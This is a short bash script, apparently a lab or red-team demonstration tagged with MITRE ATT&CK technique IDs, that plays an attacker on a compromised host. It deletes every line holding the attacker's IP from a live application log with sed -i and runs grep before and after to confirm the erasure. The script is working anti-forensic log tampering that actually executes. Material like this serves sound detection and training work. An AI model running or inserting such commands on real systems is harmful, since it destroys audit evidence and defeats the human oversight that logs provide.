#!/bin/bash
# A1 — Edit a line: remove the attacker's IP from the application log.   MITRE T1685.006 (T1070.002); T1565.001
echo "[attacker@victim-01 ~]# grep -c 203.0.113.9 /var/log/app/app.log"
grep -c 203.0.113.9 /var/log/app/app.log
echo "[attacker@victim-01 ~]# sed -i '/203.0.113.9/d' /var/log/app/app.log"
sed -i '/203.0.113.9/d' /var/log/app/app.log
echo "[attacker@victim-01 ~]# grep -c 203.0.113.9 /var/log/app/app.log"
grep -c 203.0.113.9 /var/log/app/app.log
echo "→ attacker IP erased from the live log."
